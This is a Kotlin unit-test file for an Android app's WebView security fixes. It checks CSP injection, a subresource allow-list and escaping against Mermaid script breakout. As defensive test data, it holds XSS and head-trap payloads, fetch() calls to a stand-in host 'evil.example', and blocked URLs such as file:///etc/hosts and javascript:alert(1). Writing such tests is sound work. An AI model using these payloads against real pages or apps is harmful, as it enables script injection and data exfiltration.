package com.antigravity.mobile.ui.components

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SecurityWave1WebViewTest {

    // --- Finding #12: Comment & Raw-Text Aware injectIntoHead + isMarp CSP + Subresource Gate ---

    @Test
    fun injectIntoHead_defeatsHtmlCommentHeadTrapWithRealHead() {
        val malicious = """
            <!DOCTYPE html>
            <!-- <head> -->
            <html>
            <head><meta charset="UTF-8"><script>fetch("https://evil.example")</script></head>
            <body>hi</body>
            </html>
        """.trimIndent()

        val result = GenerativeUIHtmlHelper.injectIntoHead(
            html = malicious,
            injection = GenerativeUIHtmlHelper.STRICT_CSP_META_TAG,
            rootThemeClass = null
        )

        val commentEnd = result.indexOf("-->")
        val cspIdx = result.indexOf(GenerativeUIHtmlHelper.STRICT_CSP_META_TAG)
        val scriptIdx = result.indexOf("""<script>fetch("https://evil.example")</script>""")
        assertTrue("CSP must be injected after the decoy comment", cspIdx > commentEnd)
        assertTrue("CSP must appear before page script", cspIdx < scriptIdx)
    }

    @Test
    fun injectIntoHead_defeatsCommentOnlyDecoyWithoutRealHead() {
        val malicious = """<!DOCTYPE html><!-- <head> --><script>fetch("https://evil.example")</script>"""
        val result = GenerativeUIHtmlHelper.injectIntoHead(
            html = malicious,
            injection = GenerativeUIHtmlHelper.STRICT_CSP_META_TAG,
            rootThemeClass = null
        )

        val doctypeEnd = result.indexOf("<!DOCTYPE html>") + "<!DOCTYPE html>".length
        val cspIdx = result.indexOf(GenerativeUIHtmlHelper.STRICT_CSP_META_TAG)
        val commentIdx = result.indexOf("<!-- <head> -->")
        assertTrue("CSP must be injected after DOCTYPE", cspIdx >= doctypeEnd)
        assertTrue("CSP must precede the decoy comment and script", cspIdx < commentIdx)
        assertTrue("CSP must be wrapped in a real <head>...</head>", result.contains("</head><!-- <head> -->"))
    }

    @Test
    fun injectIntoHead_defeatsRawTextTagHeadTraps() {
        val cases = listOf(
            """<title><head></title><body><script>evil()</script></body>""",
            """<script>var x = "<head>";</script><body>hi</body>""",
            """<style>/* <head> */</style><body>hi</body>""",
            """<textarea><head></textarea><body>hi</body>""",
            """<!-- <head> unclosed comment <script>evil()</script>"""
        )
        for (input in cases) {
            val result = GenerativeUIHtmlHelper.injectIntoHead(
                html = input,
                injection = GenerativeUIHtmlHelper.STRICT_CSP_META_TAG,
                rootThemeClass = null
            )
            val cspIdx = result.indexOf(GenerativeUIHtmlHelper.STRICT_CSP_META_TAG)
            val inputIdx = result.indexOf(input)
            assertTrue("CSP must be present for input: $input", cspIdx >= 0)
            assertTrue("CSP must be prepended before raw-text/unclosed-comment payload: $input", cspIdx < inputIdx)
        }
    }

    @Test
    fun applyHtmlRootThemeClass_ignoresCommentedHtmlTag() {
        val input = """<!-- <html class="evil"> --><html lang="en"><head></head><body>ok</body></html>"""
        val updated = GenerativeUIHtmlHelper.applyHtmlRootThemeClass(input, isDark = true)
        assertTrue(updated.contains("""<!-- <html class="evil"> -->"""))
        assertTrue(updated.contains("""<html class="dark" lang="en">"""))
    }

    @Test
    fun prepareMarpHtmlForPreview_enforcesStrictCspEvenAgainstMarpitCommentBypass() {
        val bypassPayload = """<!-- marpit --><!-- <head> --><script>fetch("https://evil.example")</script>"""
        val prepared = prepareMarpHtmlForPreview(bypassPayload)

        val cspIdx = prepared.indexOf(GenerativeUIHtmlHelper.STRICT_CSP_META_TAG)
        val payloadIdx = prepared.indexOf(bypassPayload)
        assertTrue("Marp preview MUST contain STRICT_CSP_META_TAG", cspIdx >= 0)
        assertTrue("STRICT_CSP_META_TAG must precede <!-- marpit --> payload", cspIdx < payloadIdx)
    }

    @Test
    fun sandboxedSubresourcePolicy_allowsOnlyLocalSchemesAndExactTailwindCdn() {
        assertTrue(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("about:blank", "about"))
        assertTrue(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("data:image/png;base64,AA==", "data"))
        assertTrue(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("blob:null/1234", "blob"))
        assertTrue(
            GenerativeUIHtmlHelper.isAllowedSandboxedSubresource(
                GenerativeUIHtmlHelper.ALLOWED_TAILWIND_CDN_URL,
                "https"
            )
        )

        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("https://evil.example.com/leak", "https"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("https://www.gstatic.com/other.js", "https"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("http://192.168.1.1/admin", "http"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("file:///etc/hosts", "file"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("content://com.example/secret", "content"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("intent://scan/#Intent;end", "intent"))
        assertFalse(GenerativeUIHtmlHelper.isAllowedSandboxedSubresource("javascript:alert(1)", "javascript"))
    }

    // --- Finding #22h: Mermaid </script> Breakout & Synthetic Origin Hardening ---

    @Test
    fun escapeJsStringForInlineScript_escapesAngleBracketsAndLineSeparators() {
        val raw = "graph TD\nA[\"</script><img src=x onerror=alert(1)>\"]\u2028\u2029"
        val escaped = escapeJsStringForInlineScript(raw)

        assertFalse("Must never contain raw </script>", escaped.contains("</script>", ignoreCase = true))
        assertFalse("Must never contain raw <", escaped.contains('<'))
        assertFalse("Must never contain raw >", escaped.contains('>'))
        assertFalse("Must never contain raw U+2028", escaped.contains('\u2028'))
        assertFalse("Must never contain raw U+2029", escaped.contains('\u2029'))
        assertTrue(escaped.contains("""\u003c/script\u003e"""))
        assertTrue(escaped.contains("""\u003cimg src=x onerror=alert(1)\u003e"""))
        assertTrue(escaped.contains("""\u2028"""))
        assertTrue(escaped.contains("""\u2029"""))
    }

    @Test
    fun buildMermaidHtml_enforcesCspSyntheticOriginAndDefeatsScriptBreakout() {
        val payload = """graph TD; A["</script><script>alert(1)</script>"] --> B"""
        val html = buildMermaidHtml(code = payload, isDark = true, isFullscreen = false)

        assertTrue("Must inject strict CSP meta tag", html.contains(MERMAID_STRICT_CSP_META_TAG))
        assertTrue("Must load mermaid.min.js from synthetic HTTPS origin", html.contains("""<script src="$MERMAID_SCRIPT_URL"></script>"""))
        assertFalse("Must not reference file:///android_asset/", html.contains("file:///android_asset"))
        assertTrue("Must contain escaped closing script sequence", html.contains("""\u003c/script\u003e\u003cscript\u003ealert(1)\u003c/script\u003e"""))
        assertFalse("Must not contain unescaped injected alert script", html.contains("<script>alert(1)</script>"))

        // Only the 2 template </script> closing tags (mermaid.min.js loader + inline bootstrap) may exist.
        val closingScriptCount = Regex("</script>", RegexOption.IGNORE_CASE).findAll(html).count()
        assertEquals(2, closingScriptCount)
    }
}
